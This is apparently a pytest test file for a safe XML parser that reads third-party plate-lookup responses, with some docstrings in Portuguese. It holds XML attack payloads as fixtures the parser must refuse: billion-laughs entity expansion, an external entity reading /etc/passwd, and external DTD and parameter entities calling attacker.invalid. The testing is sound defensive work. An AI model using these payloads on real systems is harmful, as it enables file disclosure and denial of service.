"""Tests of ``providers.safe_xml`` (TC-29): the XML of a third party is never trusted."""

import pytest

from providers.safe_xml import MalformedXmlError, child_text, parse_xml

ROOT = "response"
BILLION_LAUGHS = (
    '<?xml version="1.0"?>'
    "<!DOCTYPE lolz ["
    '<!ENTITY lol "lol">'
    '<!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">'
    '<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">'
    "]>"
    "<response><plate>&lol3;</plate></response>"
)
EXTERNAL_ENTITY = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE data [<!ENTITY secret SYSTEM "file:///etc/passwd">]>'
    "<response><plate>&secret;</plate></response>"
)
EXTERNAL_DTD = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE response SYSTEM "http://attacker.invalid/evil.dtd">'
    "<response><plate>ABC1D23</plate></response>"
)
PARAMETER_ENTITY = (
    '<?xml version="1.0"?>'
    '<!DOCTYPE response [<!ENTITY % remote SYSTEM "http://attacker.invalid/x"> %remote;]>'
    "<response><plate>ABC1D23</plate></response>"
)


class TestParseXml:
    """Safe reading of the document."""

    def test_valid_document_is_read(self) -> None:
        """Um XML bem formado, com o elemento principal esperado, é lido normalmente."""

        # Arrange
        text = "<response><plate>ABC1D23</plate></response>"

        # Act
        root = parse_xml(text, expected_root=ROOT)

        # Assert
        assert root.tag == ROOT
        assert root.findtext("plate") == "ABC1D23"

    @pytest.mark.parametrize(
        "text",
        [BILLION_LAUGHS, EXTERNAL_ENTITY, EXTERNAL_DTD, PARAMETER_ENTITY],
        ids=["expansao-de-entidades", "entidade-externa", "dtd-externo", "entidade-de-parametro"],
    )
    def test_document_with_dtd_or_entities_is_refused(self, text: str) -> None:
        """Um XML malicioso, com entidades ou DTD, é recusado antes de ser interpretado."""

        # Arrange / Act / Assert
        with pytest.raises(MalformedXmlError, match="forbidden construct"):
            parse_xml(text, expected_root=ROOT)

    @pytest.mark.parametrize("text", ["<response><plate>", "isto não é xml", ""])
    def test_malformed_document_is_refused(self, text: str) -> None:
        """Um texto que não é um XML bem formado é recusado."""

        # Arrange / Act / Assert
        with pytest.raises(MalformedXmlError, match="malformed"):
            parse_xml(text, expected_root=ROOT)

    def test_document_with_another_root_is_refused(self) -> None:
        """Um XML cujo elemento principal não é o esperado é recusado."""

        # Arrange
        text = "<outra><plate>ABC1D23</plate></outra>"

        # Act / Assert
        with pytest.raises(MalformedXmlError, match="root must be <response>"):
            parse_xml(text, expected_root=ROOT)

    def test_refusal_is_a_value_error_so_the_adapter_can_map_it(self) -> None:
        """A recusa é um erro de valor, que o adaptador converte em resposta inválida."""

        # Arrange / Act
        error = MalformedXmlError("x")

        # Assert
        assert isinstance(error, ValueError)


class TestChildText:
    """Text of a child element."""

    def test_text_is_returned_without_surrounding_spaces(self) -> None:
        """O texto do elemento é devolvido sem os espaços das pontas."""

        # Arrange
        root = parse_xml("<response><plate>  ABC1D23 </plate></response>", expected_root=ROOT)

        # Act
        text = child_text(root, "plate")

        # Assert
        assert text == "ABC1D23"

    @pytest.mark.parametrize(
        "xml",
        ["<response/>", "<response><plate/></response>", "<response><plate>   </plate></response>"],
        ids=["ausente", "vazio", "so-espacos"],
    )
    def test_absent_or_empty_element_has_no_text(self, xml: str) -> None:
        """Um elemento que não existe ou está vazio não tem texto."""

        # Arrange
        root = parse_xml(xml, expected_root=ROOT)

        # Act
        text = child_text(root, "plate")

        # Assert
        assert text is None
